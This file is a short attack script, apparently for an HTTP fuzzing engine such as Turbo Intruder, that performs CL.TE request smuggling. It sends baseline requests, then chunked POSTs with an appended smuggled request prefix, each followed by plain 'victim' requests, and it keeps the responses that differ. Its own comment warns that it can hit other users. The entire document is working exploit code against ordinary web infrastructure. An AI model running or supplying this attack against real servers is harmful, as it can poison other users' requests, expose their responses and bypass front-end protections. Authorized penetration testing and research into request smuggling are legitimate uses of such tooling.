// CL.TE request smuggling (HTTP Request Smuggler CL-TE): target.req is a chunked POST with a Content-Length header and the body 0\r\n\r\n, no %s. 5 rounds of target.req plus a smuggled prefix (base_input, default GET /robots.txt) then 4 plain copies; keeps responses unlike 3 baseline copies. Can hit other users.
fn queue_requests(target, wordlists) {
    let engine = request_engine(#{ endpoint: target.endpoint, concurrent_connections: 5, requests_per_connection: 1, resume_ssl: false, timeout: 10, pipeline: false, max_retries_per_request: 0 });
    let prefix = if target.base_input == "" { "GET /robots.txt HTTP/1.1\r\nX-Ignore: X" } else { target.base_input };
    if !prefix.contains("\r") { prefix.replace("\n", "\r\n"); }
    engine.set_state("learnt", 0);
    for i in 0..3 { engine.queue(target.req, (), #{ learn: 1, label: "baseline" }); }
    while engine.state("learnt") < 3 { sleep(50); }
    for turn in 0..5 {
        // The engine fixes Content-Length, so the front-end forwards the prefix too.
        engine.queue(target.req + prefix, (), #{ label: "attack" });
        for i in 0..4 {
            engine.queue(target.req, (), #{ label: "victim" });
            sleep(50);
        }
        sleep(1000);
    }
}
fn handle_response(req, interesting) {
    if req.label == "baseline" {
        let engine = req.engine;
        engine.set_state("learnt", engine.state("learnt") + 1);
    } else if interesting {
        table.add(req);
    }
}
